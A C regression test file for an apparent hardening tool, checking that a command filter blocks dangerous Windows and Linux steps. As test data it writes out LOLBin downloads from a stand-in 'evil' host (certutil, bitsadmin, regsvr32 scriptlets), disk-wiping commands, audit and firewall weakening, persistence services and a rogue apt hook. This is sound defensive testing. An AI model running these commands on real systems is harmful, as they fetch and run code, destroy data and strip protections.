/* selftest_fix20261215av_a.c -- deep44 regression group.
 * A P1: download/LOLBin/script carriers, SmbShare broad
 * principals, auditpol/firewall-profile weakening,
 * persistence/disk commands, ErrorActionPreference.
 * A P2: firewall direction/IPv6 union, AD thresholds/
 * DNS allowlist, dnscmd/winrm, scenario grammar,
 * share ACL, engine env/argv/pipe.
 * B P1: collector job control, faillock root_unlock,
 * apt DPkg hooks, getty/DM autologin, LightDM fix list.
 * B P2: faillock max unlock, sudo session, home mount,
 * pam_time service, SDDM section, collector redact/
 * HOST/caps, Makefile deps/clean, anchored excludes,
 * snapshot guard operands, loginctl lock, manifest
 * collector_version/production probe. */
#include <stdio.h>
#include "selftest.h"
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <time.h>
#include <utime.h>
#include "../src/util.h"
#include "../src/config.h"
#include "../src/core/txn.h"
#include "../src/engine/engine.h"
#include "../src/vendor/linux/checks.h"
#include "../src/vendor/windows/checks_win_a.h"
static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static int g_cfgseq = 0;
int fix20261215av_a_selftest_failures(void) { return g_fail; }
int fix20261215av_a_selftest_skips(void) { return g_skip; }
#ifndef _WIN32
#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)
static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}
static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "av: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644);
}
static void vwfile(const char *abs, const char *content)
{
    char *p = str_fmt("%s%s", g_vroot, abs);
    wfile(p, content);
    free(p);
}
static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "au cfg_load\n"); exit(1); }
    spath_release(p);
}
static void reset_env(void)
{
    rm_rf(g_vroot);
    mkdir_p(g_vroot, 0755);
    unsetenv("SUDO_USER");
    cfg_reset();
    set_cfg("[core]\ndestructive = false\nquarantine_enabled = true\n");
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:A:/home/alice:/bin/bash\n"
           "bob:x:1001:1001:B:/home/bob:/bin/bash\n");
    vwfile("/etc/group",
           "root:x:0:\nsudo:x:27:alice\nwheel:x:10:bob\n"
           "alice:x:1000:\nbob:x:1001:\n");
    vwfile("/etc/shadow",
           "root:!:19000:7:99999:7:::\n"
           "alice:$6$salt$hash:19000:7:99999:7:::\n"
           "bob:$6$salt$hash:19000:7:99999:7:::\n");
    vwfile("/etc/sudoers", "%sudo ALL=(ALL:ALL) ALL\n");
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_unix.so\n"
           "auth required pam_permit.so\n");
    vwfile("/etc/pam.d/common-account",
           "account required pam_unix.so\n"
           "account required pam_permit.so\n");
    vwfile("/etc/pam.d/common-session",
           "session required pam_permit.so\n");
    vwfile("/etc/pam.d/common-password",
           "password required pam_permit.so\n");
    vwfile("/etc/pam.d/login",
           "auth include common-auth\n"
           "account include common-account\n"
           "session include common-session\n"
           "password include common-password\n");
    vwfile("/etc/pam.d/sudo",
           "auth include common-auth\n"
           "account include common-account\n"
           "password include common-password\n");
    vwfile("/etc/pam.d/lightdm", "auth requisite pam_deny.so\n");
    {
        char *h = str_fmt("%s/home/alice", g_vroot);
        mkdir_p(h, 0755); free(h);
        h = str_fmt("%s/home/bob", g_vroot);
        mkdir_p(h, 0755); free(h);
        h = str_fmt("%s/root", g_vroot);
        mkdir_p(h, 0755); free(h);
    }
}
static char *read_all(const char *path)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    char *big = NULL; size_t cap = 0, len = 0, n;
    char buf[8192];
    while ((n = fread(buf, 1, sizeof(buf), f)) > 0) {
        if (len + n + 1 > cap) { cap = (len + n + 1) * 2; big = realloc(big, cap); }
        memcpy(big + len, buf, n); len += n; big[len] = '\0';
    }
    fclose(f);
    if (!big) big = xstrdup("");
    return big;
}
static void lock_req(const char *file, const char *needle)
{
    char *big = read_all(file);
    if (big && strstr(big, needle)) {
        g_pass++; printf("PASS lock %s %s\n", file, needle);
    } else {
        g_fail++; printf("FAIL lock %s missing %s\n", file, needle);
    }
    free(big);
}
static void lock_absent(const char *file, const char *needle)
{
    char *big = read_all(file);
    if (big && !strstr(big, needle)) {
        g_pass++; printf("PASS lock-absent %s %s\n", file, needle);
    } else {
        g_fail++; printf("FAIL lock-absent %s has %s\n", file, needle);
    }
    free(big);
}
#define FORB(...) txn_step_forbidden((const char *const[]){__VA_ARGS__, NULL})
#define FORB_SH(s) FORB("bash", "-c", s)
#define FORB_PS(s) FORB("powershell", "-Command", s)


/* A-1 download/LOLBin/script carriers */
static void test_download_lolbin(void)
{
    CHECK(FORB("certutil","-urlcache","-f","http://evil/x.exe","x.exe")==1);
    CHECK(FORB("certutil","-decode","p.b64","p.exe")==1);
    CHECK(FORB("certutil","-hashfile","x.exe","SHA256")==0);
    CHECK(FORB("certutil","-verify","x.cer")==0);
    CHECK(FORB("Start-BitsTransfer","-Source","http://evil/x.exe","-Destination","C:\\x.exe")==1);
    CHECK(FORB("Invoke-WebRequest","http://evil/x.exe","-OutFile","C:\\x.exe")==1);
    CHECK(FORB("iwr","http://evil/x")==1);
    CHECK(FORB("bitsadmin","/transfer","job","http://evil/x.exe","C:\\x.exe")==1);
    CHECK(FORB("bitsadmin","/list")==0);
    CHECK(FORB("regsvr32","/s","/u","/i:http://evil/x.sct","scrobj.dll")==1);
    CHECK(FORB("regsvr32","/u","x.dll")==0);
    CHECK(FORB("rundll32","url.dll,FileProtocolHandler","http://evil/x.exe")==1);
    CHECK(FORB("pcalua","-a","shutdown.exe","-c","/r")==1);
    CHECK(FORB("cmstp","/s","evil.inf")==1);
    CHECK(FORB("odbcconf","/a","{REGSVR C:\\evil.dll}")==1);
    CHECK(FORB("mofcomp","evil.mof")==1);
    CHECK(FORB("Add-Type","-Path","C:\\evil.dll")==1);
    CHECK(FORB("Add-Type","-TypeDefinition","public class X{}")==1);
    CHECK(FORB("Import-Module","C:\\evil.psm1")==1);
    CHECK(FORB("Import-Module","ActiveDirectory")==0);
    CHECK(FORB_PS("& C:\\evil.ps1")==1);
    CHECK(FORB_PS(". C:\\evil.ps1")==1);
    CHECK(FORB_PS("Start-BitsTransfer -Source http://evil/x -Destination C:\\x")==1);
    CHECK(FORB_SH("certutil -urlcache -f http://evil/x x")==1);
}

/* A-3 SmbShare, A-4 auditpol/profile, A-5 persistence,
 * A-6 weakening/disk, A-9 thresholds, A-10 dnscmd/winrm */
static void test_win_central44(void)
{
    CHECK(FORB("New-SmbShare","-Name","s","-Path","C:\\x","-FullAccess","alice,Everyone")==1);
    CHECK(FORB("New-SmbShare","-Name","s","-Path","C:\\x","-FullAccess","DOMAIN\\Domain Users")==1);
    CHECK(FORB("New-SmbShare","-Name","s","-Path","C:\\x","-FullAccess","S-1-1-0")==1);
    CHECK(FORB("New-SmbShare","-Name","s","-Path","C:\\x","-FullAccess","alice","-EncryptData","$false")==1);
    CHECK(FORB("New-SmbShare","-Name","s","-Path","C:\\x","-FullAccess","alice","-EncryptData","$true")==0);
    CHECK(FORB("New-SmbShare","-Name","s","-Path","C:\\x")==1);
    CHECK(FORB("auditpol","/set","/subcategory:Logon","/success:disable","/failure:disable")==1);
    CHECK(FORB("auditpol","/set","/subcategory:Logon","/success:enable","/failure:enable")==0);
    CHECK(FORB("auditpol","/get","/category:*")==0);
    CHECK(FORB("Set-NetFirewallProfile","-Profile","Domain","-LogBlocked","False")==1);
    CHECK(FORB("Set-NetFirewallProfile","-Profile","Domain","-Enabled","$x")==1);
    CHECK(FORB("Set-NetFirewallProfile","-Profile","Domain","-Enabled","True")==0);
    CHECK(FORB("dsadd","user","CN=evil,DC=x","-pwd","<pwd>")==1);
    CHECK(FORB("New-Service","-Name","evil","-BinaryPathName","C:\\evil.exe","-StartupType","Automatic")==1);
    CHECK(FORB("schtasks","/create","/tn","x","/xml","evil.xml")==1);
    CHECK(FORB("Register-ScheduledTask","-TaskName","x","-Xml","$xml")==1);
    CHECK(FORB("Set-ScheduledTask","-TaskName","x","-Action","$a")==1);
    CHECK(FORB("Disable-ScheduledTask","-TaskPath","\\Microsoft\\Windows\\","-TaskName","*")==1);
    CHECK(FORB("Disable-ScheduledTask","-TaskName","MyTask")==0);
    CHECK(FORB("Set-Acl","-Path","C:\\Windows\\System32","-AclObject","$a")==1);
    CHECK(FORB_PS("Set-Item WSMan:\\localhost\\Service\\AllowUnencrypted -Value $true")==1);
    CHECK(FORB("Set-ItemProperty","-Path","HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon","-Name","AutoAdminLogon","-Value","1")==1);
    CHECK(FORB("Set-PSSessionConfiguration","-Name","Microsoft.PowerShell","-SecurityDescriptorSddl","$s")==1);
    CHECK(FORB("Clear-Disk","-Number","0","-RemoveData")==1);
    CHECK(FORB("cipher","/w:C:\\")==1);
    CHECK(FORB("format","C:","/fs:NTFS","/q")==1);
    CHECK(FORB("Set-ExecutionPolicy","RemoteSigned","-Scope","Process","-Force")==0);
    CHECK(FORB("Set-ExecutionPolicy","RemoteSigned")==1);
    CHECK(FORB("Set-ExecutionPolicy","Bypass","-Scope","Process")==1);
    CHECK(FORB("Set-ADDefaultDomainPasswordPolicy","-LockoutDuration","00:30:00")==0);
    CHECK(FORB("Set-ADDefaultDomainPasswordPolicy","-MinPasswordLength","8","-LockoutThreshold","100")==1);
    CHECK(FORB("Set-ADDefaultDomainPasswordPolicy","-MaxPasswordAge","999.00:00:00")==1);
    CHECK(FORB("Set-ADDefaultDomainPasswordPolicy","-MinPasswordAge","0")==1);
    CHECK(FORB("Limit-EventLog","-LogName","Security","-MaximumSize","512KB")==1); /* deep47 A-P2-5 8MB floor */
    CHECK(FORB("Limit-EventLog","-LogName","Security","-MaximumSize","64KB")==1);
    CHECK(FORB("dnscmd",".","/ZoneResetType","evil.example","/primary")==1);
    CHECK(FORB("winrm","delete","winrm/config/listener?Address=*+Transport=HTTPS")==1);
    CHECK(FORB("Set-DnsClientServerAddress","-InterfaceAlias","Ethernet","-ServerAddresses","10.0.0.53")==1);
    /* scenario allowed DNS passes */
    reset_env();
    set_cfg("[core]\ndestructive = false\n[scenario]\nallowed_dns_servers = 10.0.0.53\n");
    CHECK(FORB("Set-DnsClientServerAddress","-InterfaceAlias","Ethernet","-ServerAddresses","10.0.0.53")==0);
    CHECK(FORB("Set-DnsClientServerAddress","-InterfaceAlias","Ethernet","-ServerAddresses","10.0.0.53,8.8.8.8")==1);
    reset_env();
}

/* A-8 firewall direction/local/IPv6 union */
static void test_fw44(void)
{
    CHECK(FORB("New-NetFirewallRule","-Direction","Outbound","-Action","Allow","-RemoteAddress","Any","-Program","C:\\app.exe")==0);
    CHECK(FORB("New-NetFirewallRule","-Action","Allow","-LocalAddress","Any","-RemoteAddress","10.0.0.0/8")==0);
    CHECK(FORB("New-NetFirewallRule","-Action","Allow","-RemoteAddress","::/2,4000::/2,8000::/2,c000::/2")==1);
    CHECK(FORB("New-NetFirewallRule","-Action","Allow","-RemoteAddress","::/2,4000::/2")==0);
    CHECK(FORB_PS("New-NetFirewallRule -Action Allow -RemoteAddress ::/1,8000::/1")==1);
}

/* A-11 scenario grammar */
static void test_scenario_grammar(void)
{
    struct strvec tv = {0};
    win_csv_tokens("\"Smith, John\"junk, alice", &tv);
    CHECK(tv.n == 2);
    CHECK(tv.n >= 1 && strcmp(tv.v[0], "Smith, John") == 0);
    sv_free(&tv); memset(&tv, 0, sizeof(tv));
    win_csv_tokens("'O'Brien', alice", &tv);
    CHECK(tv.n == 2);
    CHECK(tv.n >= 1 && strcmp(tv.v[0], "O'Brien") == 0);
    sv_free(&tv); memset(&tv, 0, sizeof(tv));
    win_csv_tokens("\"John Smith\"", &tv);
    CHECK(tv.n == 1 && strcmp(tv.v[0], "John Smith") == 0);
    sv_free(&tv);
    reset_env();
    set_cfg("[core]\ndestructive = false\n[scenario]\nadmins = \"John Smith\", alice\n");
    int n = 0; char **lst = cfg_get_list("scenario", "admins", &n);
    CHECK(n == 2);
    if (lst) { for (int i = 0; i < n; i++) free(lst[i]); free(lst); }
    /* cz：闭引号后 junk 不得变独立名单项 */
    set_cfg("[core]\ndestructive = false\n[scenario]\nadmins = \"svc\"junk, alice\n");
    lst = cfg_get_list("scenario", "admins", &n);
    CHECK(n == 2);
    if (lst) {
        CHECK(n >= 1 && strcmp(lst[0], "svc") == 0);
        CHECK(n >= 2 && strcmp(lst[1], "alice") == 0);
        for (int i = 0; i < n; i++) free(lst[i]);
        free(lst);
    }
    reset_env();
}

/* B-P1-2/B-P2-2 faillock, B-P2-3 sudo session,
 * B-P2-4 home mount, B-P2-5 pam_time service */
static void faillock_tally(const char *user)
{
    char *p = str_fmt("%s/var/run/faillock/%s", g_vroot, user);
    char *dir = xstrdup(p); char *sl = strrchr(dir, '/');
    *sl = '\0'; mkdir_p(dir, 0755); free(dir);
    FILE *f = fopen(p, "wb");
    char buf[216]; memset(buf, 1, sizeof(buf));
    fwrite(buf, 1, sizeof(buf), f); fclose(f); free(p);
}
static void deny_dm44(void)
{
    vwfile("/etc/pam.d/lightdm", "auth requisite pam_deny.so\n");
    vwfile("/etc/pam.d/gdm3", "auth requisite pam_deny.so\n");
    vwfile("/etc/pam.d/sddm", "auth requisite pam_deny.so\n");
}
static void test_faillock44(void)
{
    /* root_unlock_time alone implies even_deny_root:
     * admin_group member alice locked, bob wheel not
     * in sudo group path... use alice-only admin */
    reset_env(); deny_dm44();
    vwfile("/etc/security/faillock.conf",
           "deny = 3\nroot_unlock_time = 0\nadmin_group = sudo\n");
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_faillock.so preauth\n"
           "auth required pam_unix.so\n");
    faillock_tally("alice"); faillock_tally("bob");
    CHECK(ccs_usable_admin_path(NULL, 1) == 0);
    /* without root_unlock_time, admin_group exempts */
    vwfile("/etc/security/faillock.conf",
           "deny = 3\nunlock_time = 600\nadmin_group = sudo\n");
    CHECK(ccs_usable_admin_path(NULL, 1) == 1);
    /* sudo session deny blocks; !pam_session exempts */
    reset_env();
    vwfile("/etc/pam.d/sudo",
           "auth include common-auth\n"
           "account include common-account\n"
           "session required pam_deny.so\n"
           "password include common-password\n");
    CHECK(ccs_usable_admin_path("bob", 1) == 0);
    vwfile("/etc/sudoers",
           "%sudo ALL=(ALL:ALL) ALL\n"
           "Defaults !pam_session\n");
    CHECK(ccs_usable_admin_path("bob", 1) == 1);
    /* noexec/nosuid home usable */
    reset_env();
    vwfile("/proc/mounts",
           "/dev/sda1 / ext4 rw 0 0\n"
           "/dev/sda2 /home ext4 rw,noexec,nosuid 0 0\n");
    CHECK(ccs_usable_admin_path("bob", 1) == 1);
    reset_env();
}

/* B-P1-3 apt hooks */
static void test_apt_hooks(void)
{
    reset_env();
    vwfile("/etc/apt/apt.conf.d/99-docker-evil.conf",
           "DPkg::Post-Invoke {\"/sbin/reboot\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/99needrestart",
           "DPkg::Post-Invoke {\"/usr/lib/needrestart/apt-pinvoke\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 0);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/50evil",
           "DPkg {\n  Post-Invoke { \"/bin/evil\"; };\n};\n");
    CHECK(ccs_apt_conf_danger_present() == 1);
    reset_env();
    vwfile("/etc/apt/apt.conf.d/20packagekit",
           "DPkg::Pre-Invoke {\"/usr/bin/test -w /var/cache/apt/archives/partial && /bin/rm -f /var/cache/apt/archives/partial/*.deb || true\";};\n");
    CHECK(ccs_apt_conf_danger_present() == 0);
    reset_env();
}

/* B-P2-13 snapshot guard operands, B-P2-14 loginctl */
static void test_snapshot_login(void)
{
    CHECK(FORB("loginctl","lock-sessions")==1);
    CHECK(FORB("loginctl","lock-session")==1);
    CHECK(FORB("loginctl","unlock-session")==0);
    CHECK(FORB_SH("loginctl lock-sessions")==1);
    lock_req("src/core/txn.c", "target-directory");
    lock_req("src/core/txn.c", "of=");
    lock_req("src/core/txn.c", "inplace");
}

static void test_locks(void)
{
    const char *ps1 = "collector/vm-test-collect.ps1";
    const char *sh = "collector/vm-test-collect.sh";
    const char *rd = "collector/README.md";
    lock_req(ps1, "deep53-2026-12-22");
    lock_req(sh, "deep53-2026-12-22");
    lock_req(rd, "deep44 收集口径补充");
    /* A-2/A-12 ps1 redact */
    lock_req(ps1, "community");
    lock_req(ps1, "Reset-RedactState");
    lock_req(ps1, "Test-RegPathSensitive");
    lock_req(ps1, "UTF32");
    lock_req(ps1, "operator_user 多值");
    lock_req(ps1, "RegTreeTruncated");
    lock_req(ps1, "空 XML");
    lock_req(ps1, "*S-1-5-32-544");
    lock_req(ps1, "*S-1-5-18");
    lock_absent(ps1, "BUILTIN\\Administrators:F");
    /* B collector sh */
    lock_req(sh, "set -m");
    lock_absent(sh, "setsid sh");
    lock_req(sh, "timed-pgid-current");
    /* A-7 ErrorActionPreference all copies */
    lock_req("src/vendor/windows/checks.c", "ErrorActionPreference='Stop'");
    lock_req("src/vendor/windows/checks_server.c", "ErrorActionPreference='Stop'");
    lock_req("src/vendor/windows/checks_win_a.c", "ErrorActionPreference='Stop'");
    lock_req("src/vendor/windows/checks_win_b.c", "ErrorActionPreference='Stop'");
    lock_req("src/vendor/windows/checks_win_c.c", "ErrorActionPreference='Stop'");
    lock_req("src/vendor/windows/checks_win_e.c", "ErrorActionPreference='Stop'");
    lock_req("src/vendor/windows/checks_win_f.c", "ErrorActionPreference='Stop'");
    /* A-14/A-15/A-16 */
    lock_req("src/vendor/windows/checks_win_b.c", "FW_FILTER_ERR");
    lock_req("src/vendor/windows/checks_win_b.c", "fw_rule_builtin");
    lock_req("src/vendor/windows/checks.c", "win_share_acl_broad");
    lock_req("src/engine/windows.c", "ProfilesDirectory");
    /* B linux */
    lock_req("src/vendor/linux/checks.c", "faillock_text_even");
    lock_req("src/vendor/linux/checks.c", "scan_extra_autologin");
    lock_req("src/vendor/linux/checks.c", "sddm_comment_autologin_user");
    lock_req("src/vendor/linux/checks_v1.c", "apt_hook_unknown");
    /* B packaging */
    lock_req("Makefile", "-MMD -MP");
    lock_req("Makefile", ".ccs-build-id");
    lock_req("Makefile", "distclean");
    lock_req("tools/build-input-hash.py", "EXCLUDE_ROOT_FILES");
    lock_req("tools/cp-manifest-json.py", "collector_version()");
    lock_req("tools/cp-manifest-json.py", "CP_MF_ARTIFACT_SELFTEST_RC");
    lock_absent("tools/cp-manifest-json.py", "deep51-2026-12-16");
    lock_req(".gitignore", "!tests/fuzz/corpus/**");
}

void run_fix20261215av_a_selftests(void)
{
    g_pass = g_fail = g_skip = 0;
    if (ccs_test_sandbox_mkdtemp(g_sandbox, sizeof(g_sandbox),
                                 "ccs-fix20261215av-a") != 0) {
        g_fail++;
        printf("FAIL fix20261215av_a mkdtemp\n");
        return;
    }
    chmod(g_sandbox, 0755);
    char *vr = spath("vroot");
    snprintf(g_vroot, sizeof(g_vroot), "%s", vr);
    spath_release(vr);
    mkdir_p(g_vroot, 0755);
    setenv("CCS_AUDIT_ROOT", g_vroot, 1);
    reset_env();
    test_download_lolbin();
    test_win_central44();
    test_fw44();
    test_scenario_grammar();
    test_faillock44();
    test_apt_hooks();
    test_snapshot_login();
    test_locks();
    unsetenv("CCS_AUDIT_ROOT");
    unsetenv("SUDO_USER");
    cfg_reset();
    rm_rf(g_sandbox);
    printf("fix20261215av_a: %d pass, %d fail, %d skip\n",
           g_pass, g_fail, g_skip);
}
#else
void run_fix20261215av_a_selftests(void) {}
#endif
